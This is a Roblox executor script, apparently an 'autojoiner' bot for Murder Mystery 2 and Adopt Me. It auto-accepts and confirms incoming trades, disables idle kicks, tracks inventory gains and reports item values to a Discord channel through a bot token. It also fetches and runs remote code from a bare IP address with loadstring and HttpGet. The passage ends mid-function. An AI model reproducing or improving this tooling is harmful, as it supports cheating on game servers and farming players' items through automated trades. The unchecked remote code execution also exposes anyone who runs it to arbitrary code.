--claude sigmer
joinGames = {
	[142823291] = true,
	[335132309] = true,
	[636649648] = true,
	[148787285830] = true,
	[920587237] = true,
}

if getgenv().__mm2_autojoiner_loaded then return end
getgenv().__mm2_autojoiner_loaded = true

repeat task.wait() until game:IsLoaded()

local HttpService = game:GetService("HttpService")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local Players = game:GetService("Players")
local TeleportService = game:GetService("TeleportService")
local LocalPlayer = Players.LocalPlayer or Players:PlayerAdded():Wait()

local ajsettings = {}
if isfile and isfile("aj.txt") then
	local ok, data = pcall(function() return HttpService:JSONDecode(readfile("aj.txt")) end)
	if ok and type(data) == "table" then ajsettings = data end
end
bottoken = bottoken or ajsettings.token
chanelid = chanelid or ajsettings.chanelid
logid = logid or ajsettings.logid
minrarity = minrarity or ajsettings.minrarity or "Godly"
tradesbeforenext = tradesbeforenext or ajsettings.tradesbeforenext or 1

local MM2_PLACES = {
	[142823291] = true,
	[335132309] = true,
	[148787285830] = true,
	[636649648] = true,
}
local ADM_PLACE = 920587237
local IS_MM2 = MM2_PLACES[game.PlaceId] == true
local IS_ADM = game.PlaceId == ADM_PLACE

if IS_ADM then
	local okTeam, errTeam = pcall(function()
		ReplicatedStorage:WaitForChild("API", 60):WaitForChild("TeamAPI/ChooseTeam", 60):InvokeServer("Parents", {
			source_for_logging = "intro_sequence",
			dont_enter_location = true
		})
	end)
	if not okTeam then warn("[adm] early ChooseTeam failed: "..tostring(errTeam)) end
end

nouse = LocalPlayer.Character or LocalPlayer.CharacterAdded:Wait()
local a = tick()

local exec, execver
do
	local ok, e1, e2 = pcall(function()
		if type(identifyexecutor) == "function" then return identifyexecutor() end
		if type(getexecutorname) == "function" then return getexecutorname(), "" end
		return "Executor", ""
	end)
	exec = (ok and e1) or "Executor"
	execver = (ok and e2) or ""
end

for _, b in pairs(getconnections(LocalPlayer.Idled)) do b:Disable() end

totalval = 0
totaldollar = 0
tradesd = 0
tradeBusy = false

task.spawn(function()
	pcall(function() settings().Rendering.QualityLevel = Enum.QualityLevel.Level01 end)
	pcall(function()
		game:GetService("UserSettings"):GetService("UserGameSettings").SavedQualityLevel =
			Enum.SavedQualitySetting.QualityLevel1
	end)
	pcall(function()
		local L = game:GetService("Lighting")
		L.GlobalShadows = false
		L.FogEnd = 1e9
		for _, e in ipairs(L:GetChildren()) do
			if e:IsA("PostEffect") then e.Enabled = false end
		end
	end)
end)

local function pressButton(button)
	local okc, conns = pcall(getconnections, button.MouseButton1Click)
	if okc and type(conns) == "table" and #conns > 0 then
		for _, c in ipairs(conns) do
			local okf, fn = pcall(function() return c.Function end)
			if okf and type(fn) == "function" then
				task.spawn(fn)
				return true
			elseif pcall(function() task.spawn(function() c:Fire() end) end) then
				return true
			end
		end
	end
	return pcall(firesignal, button.MouseButton1Click)
end

print(1)

if IS_MM2 then

-- auto-accept: generation token kills the previous loop when a new offer arrives,
-- so only ONE accept loop ever runs (the original spawned an infinite loop per event)
local autoAcceptGen = 0
game.ReplicatedStorage.Trade.UpdateTrade.OnClientEvent:Connect(function(nub)
	if type(nub) ~= "table" or nub.LastOffer == nil then return end
	autoAcceptGen = autoAcceptGen + 1
	local myGen = autoAcceptGen
	local offer = nub.LastOffer
	task.spawn(function()
		while autoAcceptGen == myGen do
			local okst, st = pcall(trads)
			if not okst or st ~= "StartTrade" then break end
			pcall(function()
				game.ReplicatedStorage.Trade.AcceptTrade:FireServer(game.PlaceId * 3, offer)
			end)
			task.wait(0.5)
		end
	end)
end)

task.spawn(function()
	local gui = LocalPlayer.PlayerGui:WaitForChild("DeviceSelect", 60)
	if not gui then return end
	while gui.Parent do
		pcall(function() pressButton(gui.Container.Phone.Button) end)
		task.wait(0.1)
	end
end)

task.spawn(function()
	local PlayerGui = LocalPlayer:WaitForChild("PlayerGui")
	local function dismiss(joinGui)
		while joinGui.Parent do
			local friends = joinGui:FindFirstChild("Friends")
			local play = friends and friends:FindFirstChild("Play")
			if friends and friends.Visible and play and play.Visible then
				pressButton(play)
			end
			local retry = joinGui:FindFirstChild("Retry")
			local retryBtn = retry and retry:FindFirstChild("Retry")
			if retry and retry.Visible and retryBtn and retryBtn.Visible then
				pressButton(retryBtn)
			end
			task.wait(0.5)
		end
	end
	local existing = PlayerGui:FindFirstChild("Join")
	if existing then task.spawn(dismiss, existing) end
	PlayerGui.ChildAdded:Connect(function(child)
		if child.Name == "Join" then task.spawn(dismiss, child) end
	end)
end)

function trads()
	local ok, res = pcall(function()
		return game.ReplicatedStorage.Trade.GetTradeStatus:InvokeServer()
	end)
	return ok and res or nil
end

function getinv()
	local ok, res = pcall(function()
		return game:GetService("ReplicatedStorage").Remotes.Extras.GetFullInventory:InvokeServer(LocalPlayer.Name).Weapons.Owned
	end)
	return (ok and type(res) == "table") and res or {}
end

local databrainrot = {}
pcall(function()
	local db = ReplicatedStorage:FindFirstChild("Database")
	local sync = db and db:FindFirstChild("Sync")
	if sync then
		local mod = require(sync)
		if type(mod) == "table" and type(mod.Weapons) == "table" then
			databrainrot = mod.Weapons
		end
	end
end)

local rarityTable = {"Common","Uncommon","Rare","Legendary","Vintage","Godly","Ancient","Unique"}
local godlyIdx = table.find(rarityTable, "Godly") or 6
local valueList = {}
pcall(function()
	local loaded = loadstring(game:HttpGet("http://109.120.157.241:5000/supreme"))()
	if type(loaded) == "table" then valueList = loaded end
end)

local function lookupValue(realName, itemType, rarity, chroma, year)
	local D = rarity
	if itemType == "Pet" then D = "Pet" end
	local v = string.lower(tostring(realName or ""))
	if chroma then
		v = "chroma " .. v
		D = "Chroma"
	end
	if D == "Classic" then D = "Vintage" end
	local bucket = valueList[D]
	if not bucket then return nil end
	local t = string.lower(tostring(itemType or ""))
	local y = tostring(year or "")
	if bucket[v] then return bucket[v] end
	if bucket[v .. " (" .. t .. ")"] then return bucket[v .. " (" .. t .. ")"] end
	if bucket[v .. " " .. t] then return bucket[v .. " " .. t] end
	if y ~= "" then
		if bucket[v .. " (" .. y .. ")"] then return bucket[v .. " (" .. y .. ")"] end
		if bucket[v .. " " .. y] then return bucket[v .. " " .. y] end
		if bucket[v .. " " .. t .. " (" .. y .. ")"] then return bucket[v .. " " .. t .. " (" .. y .. ")"] end
		if bucket[v .. " (" .. t .. ") (" .. y .. ")"] then return bucket[v .. " (" .. t .. ") (" .. y .. ")"] end
	end
	return nil
end

local dollarValues = {}
task.spawn(function()
	local ok, res = pcall(function()
		return game:HttpGet("https://api.project-reverse.org/valuables/get-game-valuables?game=mm2")
	end)
	if not ok or not res then return end
	local ok2, decoded = pcall(function() return HttpService:JSONDecode(res) end)
	if not ok2 or not decoded or not decoded.data then return end
	for _, v in ipairs(decoded.data) do
		if v.name and v.price then
			dollarValues[v.name] = v.price
			dollarValues[string.lower(v.name)] = v.price
		end
	end
	print("[mm2] Dollars loaded: " .. #decoded.data .. " entries")
end)

local function lookupDollar(realName, itemType)
	local n = tostring(realName or "")
	if n == "" then return 0 end
	local t = tostring(itemType or "")
	local candidates = {
		n, string.lower(n),
		n .. " (" .. t .. ")", string.lower(n .. " (" .. t .. ")"),
		n .. " " .. t, string.lower(n .. " " .. t),
	}
	for _, key in ipairs(candidates) do
		if dollarValues[key] then return dollarValues[key] end
	end
	return 0
end

local function itemName(dataId)
	local entry = databrainrot[dataId]
	return (entry and entry.ItemName) or tostring(dataId)
end

local function getItemValue(dataid)
	local entry = databrainrot[dataid]
	if not entry then return 0, 0 end
	local value = lookupValue(entry.ItemName, entry.ItemType, entry.Rarity, entry.Chroma == true, entry.Year)
	if not value then
		local idx = table.find(rarityTable, entry.Rarity)
		if idx and idx >= godlyIdx then value = 2 else value = 1 end
	end
	local dollars = lookupDollar(entry.ItemName, entry.ItemType)
	return value, dollars
end

-- frame pool: reuse GUI frames instead of creating new ones each trade
task.spawn(function()
	local Modules = ReplicatedStorage:WaitForChild("Modules", 20)
	if not Modules then return end
	local invModInst = Modules:WaitForChild("InventoryModule", 15)
	local itemModInst = Modules:WaitForChild("ItemModule", 15)
	if not (invModInst and itemModInst) then return end
	local okMod, InventoryModule = pcall(require, invModInst)
	local okItem, ItemModule = pcall(require, itemModInst)
	if not (okMod and type(InventoryModule) == "table") then return end

	local newItemTpl = invModInst:FindFirstChild("NewItem")
	local defaultGridTpl = invModInst:FindFirstChild("ItemGridLayout")
	local framePool = {}
	local MAX_POOL = 120
	local POOL_CHUNK = 8
	local warming = false

	local function resetRecycledFrame(f)
		if type(getconnections) == "function" then
			local cont = f:FindFirstChild("Container")
			local btn = cont and cont:FindFirstChild("ActionButton")
			if btn then
				pcall(function()
					for _, c in ipairs(getconnections(btn.MouseButton1Click)) do c:Disconnect() end
				end)
			end
		end
		local tags = f:FindFirstChild("Tags")
		if tags then
			for _, child in ipairs(tags:GetChildren()) do
				if child:IsA("Frame") then child.Visible = false end
			end
		end
		f.Visible = true
		f.LayoutOrder = 0
	end

	local function warmPool(targetCount)
		if warming or not newItemTpl then return end
		warming = true
		task.spawn(function()
			local target = math.min(MAX_POOL, targetCount or 60)
			while #framePool < target do
				local n = math.min(POOL_CHUNK, target - #framePool)
				for _ = 1, n do
					local okClone, c = pcall(function() return newItemTpl:Clone() end)
					if okClone and c then table.insert(framePool, c) end
				end
				task.wait()
			end
			warming = false
		end)
	end
	warmPool(60)

	-- recycle frames when trade GUI closes
	task.spawn(function()
		if type(getconnections) ~= "function" then return end
		local pg = LocalPlayer:WaitForChild("PlayerGui")
		local hooked = {}
		local function hookTradeGui(tg)
			if not (tg and tg:IsA("ScreenGui") and not hooked[tg]) then return end
			if tg.Name ~= "TradeGUI" and tg.Name ~= "TradeGUI_Phone" then return end
			hooked[tg] = true
			tg:GetPropertyChangedSignal("Enabled"):Connect(function()
				if tg.Enabled then return end
				task.defer(function()
					if tg.Enabled then return end
					local itemsRoot = tg:FindFirstChild("Container")
						and tg.Container:FindFirstChild("Items")
						and tg.Container.Items:FindFirstChild("Main")
					if not itemsRoot then return end
					for _, cat in ipairs({"Weapons", "Pets"}) do
						local catF = itemsRoot:FindFirstChild(cat)
						local cur = catF and catF:FindFirstChild("Items")
							and catF.Items:FindFirstChild("Container")
							and catF.Items.Container:FindFirstChild("Current")
						local cont = cur and cur:FindFirstChild("Container")
						if cont then
							for _, child in ipairs(cont:GetChildren()) do
								if child:IsA("Frame") and #framePool < MAX_POOL then
									child.Parent = nil
									resetRecycledFrame(child)
									table.insert(framePool, child)
								elseif child:IsA("UIGridLayout") then
									child:Destroy()
								end
							end
						end
					end
				end)
			end)
		end
		hookTradeGui(pg:FindFirstChild("TradeGUI"))
		hookTradeGui(pg:FindFirstChild("TradeGUI_Phone"))
		pg.ChildAdded:Connect(hookTradeGui)
	end)

	-- fast inventory frame generation
	local origGenFrames = InventoryModule.GenerateNewInventoryFrames
	if type(origGenFrames) == "function" and not InventoryModule.__ajFastGen then
		InventoryModule.__ajFastGen = true
		local HOLIDAY_TABS = { Christmas = true, Halloween = true }
		InventoryModule.GenerateNewInventoryFrames = function(invData, mainFrame, gridTemplate)
			if not (mainFrame and newItemTpl and okItem and type(ItemModule) == "table"
				and type(invData) == "table" and type(invData.Data) == "table") then
				return origGenFrames(invData, mainFrame, gridTemplate)
			end
			local baseGrid = gridTemplate or (InventoryModule.GUI and InventoryModule.GUI.ItemGridLayout) or defaultGridTpl
			local createdAny = false
			for catName, catData in pairs(invData.Data) do
				local catFrame = mainFrame:FindFirstChild(catName)
				local items = catFrame and catFrame:FindFirstChild("Items")
				local itemsCont = items and items:FindFirstChild("Container")
				if itemsCont and type(catData) == "table" then
					for tabName, itemsMap in pairs(catData) do
						local holiday = itemsCont:FindFirstChild("Holiday")
						local holidayCont = holiday and holiday:FindFirstChild("Container")
						local tabFrame = itemsCont:FindFirstChild(tabName)
							or (holidayCont and holidayCont:FindFirstChild(tabName))
						local cont = tabFrame and tabFrame:FindFirstChild("Container")
						if tabFrame and cont and type(itemsMap) == "table" then
							for _, child in ipairs(cont:GetChildren()) do
								if child:IsA("UIGridLayout") then child:Destroy() end
							end
							for itemKey, itemObj in pairs(itemsMap) do
								if itemObj.Frame == nil then
									local frame = table.remove(framePool)
									if not frame then frame = newItemTpl:Clone() end
									ItemModule.DisplayItem(frame, itemObj, nil, false)
									frame.LayoutOrder = itemObj.LayoutOrder or 0
									frame.Parent = cont
									itemObj.Frame = frame
									createdAny = true
								end
							end
							if baseGrid then
								local grid = baseGrid:Clone()
								local sizer = tabFrame:FindFirstChild("ItemSizer")
									or (tabFrame.Parent and tabFrame.Parent.Parent and tabFrame.Parent.Parent:FindFirstChild("ItemSizer"))
								if sizer then
									local cell = grid.CellSize
									grid.CellSize = UDim2.new(cell.X.Scale, cell.X.Offset, 0, sizer.AbsoluteSize.Y)
								end
								grid.Parent = cont
								if HOLIDAY_TABS[tabName] then
									grid:GetPropertyChangedSignal("AbsoluteContentSize"):Connect(function()
										tabFrame.Size = UDim2.new(1, 0, 0, grid.AbsoluteContentSize.Y + 49)
									end)
									tabFrame.Size = UDim2.new(1, 0, 0, grid.AbsoluteContentSize.Y + 49)
								else
									grid:GetPropertyChangedSignal("AbsoluteContentSize"):Connect(function()
										tabFrame.CanvasSize = UDim2.new(0, 0, 0, grid.AbsoluteContentSize.Y + 5)
									end)
									tabFrame.CanvasSize = UDim2.new(0, 0, 0, grid.AbsoluteContentSize.Y + 5)
								end
							end
						end
					end
				end
			end
			if createdAny then warmPool(60) end
			return invData
		end
	end

	-- debounce rapid UpdateInventory calls
	local origUpdate = InventoryModule.UpdateInventory
	if type(origUpdate) == "function" and not InventoryModule.__ajDebounced then
		InventoryModule.__ajDebounced = true
		local pending = false
		local lastMain, lastInv
		InventoryModule.UpdateInventory = function(mainFrame, invObj)
			lastMain, lastInv = mainFrame, invObj
			if pending then return end
			pending = true
			task.defer(function()
				pending = false
				if lastMain and lastInv then pcall(origUpdate, lastMain, lastInv) end
			end)
		end
	end
end)

local zamltable = {"Common","Uncommon","Rare","Legendary","Classic","Godly","Ancient","Unique"}
local minzaml = table.find(zamltable, minrarity) or table.find(zamltable, "Godly")
urnubitems = {}
task.spawn(function() urnubitems = getinv() end)

function ischanged()
	local currentInventory = getinv()
	local changes = {}
	local hasChanged = false
	for item, amount in pairs(currentInventory) do
		local oldAmount = urnubitems[item] or 0
		if amount ~= oldAmount then
			changes[item] = amount - oldAmount
			hasChanged = true
		end
	end
	for item, oldAmount in pairs(urnubitems) do
		if currentInventory[item] == nil then
			changes[item] = -oldAmount
			hasChanged = true
		end
	end
	if hasChanged then
		urnubitems = currentInventory
		return true, changes
	end
	return false
end

local changMsgId = nil
local changGained = {}
function chang(inve)
	if not (bottoken and bottoken ~= "" and logid and logid ~= "") then return end
	for i, v in pairs(inve) do
		changGained[i] = (changGained[i] or 0) + v
	end
	local list = {}
	local newval = 0
	local newdollar = 0
	for i, amt in pairs(changGained) do
		local value, dollars = getItemValue(i)
		table.insert(list, { name = itemName(i), amount = amt, value = value, dollars = dollars })
		newval = newval + value * amt
		newdollar = newdollar + dollars * amt
	end
	totalval = newval
	totaldollar = newdollar
	table.sort(list, function(aa, b) return (aa.value * aa.amount) > (b.value * b.amount) end)
	local itemsText = ""
	for _, v in ipairs(list) do
		itemsText = itemsText .. string.format("%s (x%s) → %s val (~$%.2f)",
			v.name, v.amount, v.value * v.amount, (v.dollars or 0) * v.amount) .. "\n"
	end
	if #itemsText > 1000 then
		local lines = {}
		for line in itemsText:gmatch("[^\r\n]+") do table.insert(lines, line) end
		while #itemsText > 1000 and #lines > 0 do
			table.remove(lines)
			itemsText = table.concat(lines, "\n")
		end
	end
	local fields = {
		{
			name = "Info",
			value = "```\n📱 Executor: "..exec.." "..execver..
					"\n💎 All new items value: "..totalval..
					"\n💰 All new items $: $"..string.format("%.2f", totaldollar).."\n```"
		},
		{
			name = "Items",
			value = "```\n"..itemsText.."\n```"
		},
	}
	local base = "https://discord.com/api/v10/channels/"..logid.."/messages"
	local body = HttpService:JSONEncode({
		embeds = {{ title = "MM2 autojoiner", color = 0x3EED50, fields = fields }}
	})
	local headers = {
		["Authorization"] = "Bot " .. bottoken,
		["Content-Type"] = "application/json"
	}
	local response
	if changMsgId then
		local okReq, res = pcall(request, { Url = base.."/"..changMsgId, Method = "PATCH", Headers = headers, Body = body })
		response = okReq and res or nil
		if not response or response.StatusCode ~= 200 then changMsgId = nil end
	end
	if not changMsgId then
		local okReq, res = pcall(request, { Url = base, Method = "POST", Headers = headers, Body = body })
		response = okReq and res or nil
		if response and response.StatusCode == 200 then
			local ok2, decoded = pcall(function() return HttpService:JSONDecode(response.Body) end)
			if ok2 and decoded and decoded.id then changMsgId = decoded.id end
		end
	end
end

-- trade monitoring
task.spawn(function()
	local lastAcceptReqAt = 0
	while true do
		local okStatus, status = pcall(trads)
		if not okStatus then
			task.wait(0.5)
			continue
		end
		if status == "StartTrade" then
			tradeBusy = true
			local timeintrade = 0
			repeat
				timeintrade = timeintrade + task.wait(0.35)
				if timeintrade >= 7 then
					pcall(function() game.ReplicatedStorage.Trade.DeclineTrade:FireServer() end)
					break
				end
			until trads() ~= "StartTrade"
			local bolean, itmes = ischanged()
			if bolean == true then
				tradesd = tradesd + 1
				task.spawn(function()
					local ok, err = pcall(chang, itmes)
					if not ok then warn("[mm2] chang failed: "..tostring(err)) end
				end)
			end
			tradeBusy = false
		elseif status == "ReceivingRequest" then
			tradeBusy = true
			if os.clock() - lastAcceptReqAt >= 0.6 then
				lastAcceptReqAt = os.clock()
				pcall(function() game.ReplicatedStorage.Trade.AcceptRequest:FireServer() end)
			end
		else
			tradeBusy = false
		end
		task.wait(0.35)
	end
end)

function inv()
	if not (bottoken and bottoken ~= "" and logid and logid ~= "") then return end
	local url = "https://discord.com/api/v10/channels/"..logid.."/messages"
	local neww = {}
	local newwval = 0
	local newwdollar = 0
	for i, v in pairs(getinv()) do
		local value, dollars = getItemValue(i)
		local dbentry = databrainrot[i]
		local layn = dbentry and dbentry.Rarity
		local weaponraritysort = layn and table.find(rarityTable, layn)
		if weaponraritysort and weaponraritysort >= minzaml then
			table.insert(neww, {
				name = itemName(i),
				amount = v,
				value = value,
				dollars = dollars
			})
			newwval = newwval + value * v
			newwdollar = newwdollar + dollars * v
		end
	end
	table.sort(neww, function(aa, b) return (aa.value * aa.amount) > (b.value * b.amount) end)
	local fields = {
		{
			name = "Info",
			value = "```\n📱 Executor: "..exec.." "..execver..
					"\n💎 Inventory value: "..newwval..
					"\n💰 Inventory $: $"..string.format("%.2f", newwdollar).."\n```"
		},
		{ name = "Inventory", value = "" },
	}
	for _, v in ipairs(neww) do
		local itemnub = string.format("%s (x%s) → %s val (~$%.2f)",
			v.name, v.amount, v.value * v.amount, (v.dollars or 0) * v.amount)
		fields[2].value = fields[2].value .. itemnub .. "\n"
	end
	if #fields[2].value > 1024 then
		local lines = {}
		for line in fields[2].value:gmatch("[^\r\n]+") do table.insert(lines, line) end
		while #fields[2].value > 1024 and #lines > 0 do
			table.remove(lines)
			fields[2].value = table.concat(lines, "\n")
		end
	end
	fields[2].value = "```\n"..fields[2].value.."\n```"
	local okReq, response = pcall(request, {
		Url = url, Method = "POST",
		Headers = { ["Authorization"] = "Bot " .. bottoken, ["Content-Type"] = "application/json" },
		Body = HttpService:JSONEncode({ embeds = {{ title = "MM2 Autojoiner", color = 0x3EED50, fields = fields }} })
	})
	if okReq and response and response.StatusCode ~= 200 then warn(response.Body) end
end

function invf()
	if not (bottoken and bottoken ~= "" and logid and logid ~= "") then return end
	local url = "https://discord.com/api/v10/channels/"..logid.."/messages"
	local inventroy = "Inventory value: "
	local talbe = {}
	local vaule = 0
	local vauleDollar = 0
	for i, v in pairs(getinv()) do
		local value, dollars = getItemValue(i)
		local dbentry = databrainrot[i]
		local layn = dbentry and dbentry.Rarity
		local weaponraritysort = layn and table.find(rarityTable, layn)
		if weaponraritysort and weaponraritysort >= minzaml then
			table.insert(talbe, { name = itemName(i), amount = v, value = value, dollars = dollars })
			vaule = vaule + value * v
			vauleDollar = vauleDollar + dollars * v
		end
	end
	inventroy = inventroy .. tostring(vaule) .. " (~$" .. string.format("%.2f", vauleDollar) .. ")\n\n"
	table.sort(talbe, function(aa, b) return (aa.value * aa.amount) > (b.value * b.amount) end)
	for _, v in ipairs(talbe) do
		local lnie = string.format("%s (x%s) → %s val (~$%.2f)",
			v.name, v.amount, v.value * v.amount, (v.dollars or 0) * v.amount)
		inventroy = inventroy .. lnie .. "\n"
	end
	local boundary = "---------------------------" .. tick()
	local body = "--" .. boundary .. "\r\n" ..
		"Content-Disposition: form-data; name=\"file\"; filename=\"items.yaml\"\r\n" ..
		"Content-Type: text/plain\r\n\r\n" ..
		inventroy .. "\r\n" ..
		"--" .. boundary .. "--\r\n"
	local okReq, response = pcall(request, {
		Url = url, Method = "POST",
		Headers = { ["Authorization"] = "Bot " .. bottoken, ["Content-Type"] = "multipart/form-data; boundary=" .. boundary },
		Body = body
	})
	if okReq and response and response.StatusCode ~= 200 and response.StatusCode ~= 201 then warn(response.Body) end
end

elseif IS_ADM then

local IsTrading
local TradeAcceptOrDeclineRequest

pcall(function()
	ReplicatedStorage:WaitForChild("API"):WaitForChild("TeamAPI/ChooseTeam"):InvokeServer("Parents", {
		source_for_logging = "intro_sequence",
		dont_enter_location = true
	})
end)

local rnsender = ""
local fod = false

task.spawn(function()
	while true do
		if IsTrading and IsTrading() then
			tradeBusy = true
			local timeintrade = 0
			repeat
				timeintrade = timeintrade + task.wait(0.35)
				if timeintrade >= 12.5 then
					if TradeAcceptOrDeclineRequest then
						pcall(function() TradeAcceptOrDeclineRequest:InvokeServer(rnsender, false) end)
					end
					break
				end
			until not (IsTrading and IsTrading())
			local bolean, itmes = ischanged()
			if bolean == true then
				tradesd = tradesd + 1
				task.spawn(function()
					local ok, err = pcall(chand, itmes)
					if not ok then warn("[adm] chand failed: "..tostring(err)) end
				end)
			end
			tradeBusy = false
		else
			fod = false
			tradeBusy = false
		end
		task.wait(0.35)
	end
end)

local playerGui = LocalPlayer:WaitForChild("PlayerGui")
local loadingScreen = playerGui:WaitForChild("AssetLoadUI", 60)
if loadingScreen then
	while loadingScreen.Enabled do task.wait(0.1) end
end

local API = ReplicatedStorage:WaitForChild("API")
local ButtonPressed = API:WaitForChild("TradingServerAPI/ButtonPressed")
local IncrementCounter = API:WaitForChild("TradingServerAPI/IncrementConsecutiveSpawnCounter")
ButtonPressed:FireServer("spawn_dialog", "Home")
task.wait(0.5)
IncrementCounter:FireServer("Home")

local tradeFrame = playerGui:WaitForChild("TradeApp", 30) and playerGui.TradeApp:WaitForChild("Frame", 30)
local Loads = require(game.ReplicatedStorage.Fsys).load
local RouterClient = Loads("RouterClient")
TradeAcceptOrDeclineRequest = RouterClient.get("TradeAPI/AcceptOrDeclineTradeRequest")
local AddItemRemote = RouterClient.get("TradeAPI/AddItemToOffer")
local AcceptNegotiationRemote = RouterClient.get("TradeAPI/AcceptNegotiation")
local ConfirmTradeRemote = RouterClient.get("TradeAPI/ConfirmTrade")
local TradeRequestReceivedRemote = RouterClient.get_event("TradeAPI/TradeRequestReceived")
local InventoryDB = Loads("InventoryDB")

function getinv()
	local ok, res = pcall(function()
		return require(game.ReplicatedStorage.ClientModules.Core.ClientData).get_data()[LocalPlayer.Name].inventory
	end)
	return (ok and type(res) == "table") and res or {}
end

local inventory = getinv()

TradeRequestReceivedRemote.OnClientEvent:Connect(function(sender)
	rnsender = sender
	pcall(function() TradeAcceptOrDeclineRequest:InvokeServer(sender, true) end)
end)

IsTrading = function()
	return tradeFrame and tradeFrame.Visible or false
end

function ischanged()
	local currentInventory = getinv()
	local changes = {}
	local hasChanged = false
	for category, items in pairs(currentInventory) do
		if type(items) == "table" then
			local oldItems = inventory[category] or {}
			for uid, itemData in pairs(items) do
				if not oldItems[uid] then
					changes[category] = changes[category] or {}
					table.insert(changes[category], itemData)
					hasChanged = true
				end
			end
		end
	end
	if hasChanged then
		inventory = currentInventory
		return true, changes
	end
	return false
end

local valueList
task.spawn(function()
	pcall(function()
		valueList = loadstring(game:HttpGet("http://109.120.157.241:5000/elvebredd"))()
	end)
end)

local function formatValue(v)
	if not v then return "0" end
	if v >= 1e9 then return string.format("%.2fB", v / 1e9) end
	if v >= 1e6 then return string.format("%.2fM", v / 1e6) end
	if v >= 1e3 then return string.format("%.2fK", v / 1e3) end
	return tostring(v)
end

local function getPetValue(petName, petProps)
	local pet = valueList and valueList.pets and valueList.pets[petName]
	if not pet then return nil end
	local baseKey
	if petProps.mega_neon then baseKey = "mvalue"
	elseif petProps.neon then baseKey = "nvalue"
	else baseKey = "rvalue" end
	local suffix = ""
	if petProps.rideable and petProps.flyable then suffix = " - flyride"
	elseif petProps.rideable then suffix = " - ride"
	elseif petProps.flyable then suffix = " - fly"
	else suffix = " - nopotion" end
	return pet[baseKey .. suffix] or pet[baseKey]
end

local function formatPetDisplay(petName, props)
	local parts = {}
	if props.mega_neon then table.insert(parts, "M") end
	if props.neon then table.insert(parts, "N") end
	if props.flyable then table.insert(parts, "F") end
	if props.rideable then table.insert(parts, "R") end
	if #parts > 0 then return "[" .. table.concat(parts) .. "] " .. petName end
	return petName
end

function chand(inve)
	if not (bottoken and bottoken ~= "" and logid and logid ~= "") then return end
	local url = "https://discord.com/api/v10/channels/"..logid.."/messages"
	local neww = {}
	local newwval = 0
	for category, list in pairs(inve) do
		local cat = InventoryDB[category]
		if cat then
			for _, itemData in pairs(list) do
				local entry = cat[itemData.id]
				if entry then
					local value = getPetValue(entry.name, itemData.properties)
					if value then
						table.insert(neww, {Name = entry.name, Properties = itemData.properties, Value = value})
						newwval = newwval + value
					end
				end
			end
		end
	end
	totalval = totalval + newwval
	local grouped = {}
	for _, item in ipairs(neww) do
		local displayName = formatPetDisplay(item.Name, item.Properties)
		if grouped[displayName] then
			grouped[displayName].Count = grouped[displayName].Count + 1
			grouped[displayName].TotalValue = grouped[displayName].TotalValue + item.Value
		else
			grouped[displayName] = { Name = displayName, Count = 1, TotalValue = item.Value }
		end
	end
	local groupedList = {}
	for _, g in pairs(grouped) do table.insert(groupedList, g) end
	table.sort(groupedList, function(aa, b) return aa.TotalValue > b.TotalValue end)
	local itemLines = {}
	for _, g in ipairs(groupedList) do
		table.insert(itemLines, string.format("%s (x%s) → %s Value", g.Name, g.Count, g.TotalValue))
	end
	while #table.concat(itemLines, "\n") > 1014 and #itemLines > 0 do table.remove(itemLines) end
	local fields = {
		{ name="Info", value="```\n📱 Executor: "..exec.." "..execver.."\n💎 New items value: "..formatValue(newwval).."\n💎 All new items value: "..formatValue(totalval).."\n```" },
		{ name="Items", value="```\n"..table.concat(itemLines, "\n").."\n```" },
	}
	local okReq, response = pcall(request, {
		Url = url, Method = "POST",
		Headers = { ["Authorization"] = "Bot " .. bottoken, ["Content-Type"] = "application/json" },
		Body = HttpService:JSONEncode({ embeds = {{ title = "ADM autojoiner", color = 0x3EED50, fields = fields }} })
	})
	if okReq and response and response.StatusCode ~= 200 then warn(response.Body) end
end

function inv()
	if not (bottoken and bottoken ~= "" and logid and logid ~= "") then return end
	local url = "https://discord.com/api/v10/channels/"..logid.."/messages"
	local neww = {}
	local newwval = 0
	local cat = InventoryDB["pets"]
	if cat then
		local pets = getinv().pets
		if type(pets) == "table" then
			for _, itemData in pairs(pets) do
				local entry = cat[itemData.id]
				if entry then
					local value = getPetValue(entry.name, itemData.properties)
					if value then
						table.insert(neww, {Name = entry.name, Properties = itemData.properties, Value = value})
						newwval = newwval + value
					end
				end
			end
		end
	end
	local grouped = {}
	for _, item in ipairs(neww) do
		local displayName = formatPetDisplay(item.Name, item.Properties)
		if grouped[displayName] then
			grouped[displayName].Count = grouped[displayName].Count + 1
			grouped[displayName].TotalValue = grouped[displayName].TotalValue + item.Value
		else
			grouped[displayName] = { Name = displayName, Count = 1, TotalValue = item.Value, Value = item.Value }
		end
	end
	local groupedList = {}
	for _, g in pairs(grouped) do table.insert(groupedList, g) end
	table.sort(groupedList, function(aa, b) return aa.TotalValue > b.TotalValue end)
	local itemLines = {}
	for _, g in ipairs(groupedList) do
		table.insert(itemLines, string.format("%s → %s (x%s)", g.Name, formatValue(g.Value), g.Count))
	end
	while #table.concat(itemLines, "\n") > 1014 and #itemLines > 0 do table.remove(itemLines) end
	local fields = {
		{ name="Info", value="```\n📱 Executor: "..exec.." "..execver.."\n💎 Inventory value: "..formatValue(newwval).."\n```" },
		{ name="Inventory", value="```\n"..table.concat(itemLines, "\n").."\n```" },
	}
	local okReq, response = pcall(request, {
		Url = url, Method = "POST",
		Headers = { ["Authorization"] = "Bot " .. bottoken, ["Content-Type"] = "application/json" },
		Body = HttpService:JSONEncode({ embeds = {{ title = "ADM Autojoiner", color = 0x3EED50, fields = fields }} })
	})
	if okReq and response and response.StatusCode ~= 200 then warn(response.Body) end
end

task.spawn(function()
	while true do
		if IsTrading() then
			if not fod then
				local foodKeys = {}
				local inv_data = inventory.food
				if type(inv_data) == "table" then
					for uid in pairs(inv_data) do table.insert(foodKeys, uid) end
				end
				if #foodKeys > 0 then
					pcall(function() AddItemRemote:FireServer(foodKeys[math.random(1, #foodKeys)]) end)
					fod = true
				end
			end
		end
		pcall(function() AcceptNegotiationRemote:FireServer() end)
		task.wait(0.35)
	end
end)

task.spawn(function()
	while true do
		if IsTrading() then
			pcall(function() ConfirmTradeRemote:FireServer() end)
		end
		task.wait(0.35)
	end
end)

invf = inv

task.spawn(function()
	while not valueList do task.wait(0.5) end
	inv()
end)

end -- IS_MM2 / IS_ADM

print(2)

function react(msgid, emoji)
	local url = "https://discord.com/api/v10/channels/"..tostring(chanelid).."/messages/"..tostring(msgid).."/reactions/"..HttpService:UrlEncode(emoji).."/@me"
	pcall(request, {
		Url = url, Method = "PUT",
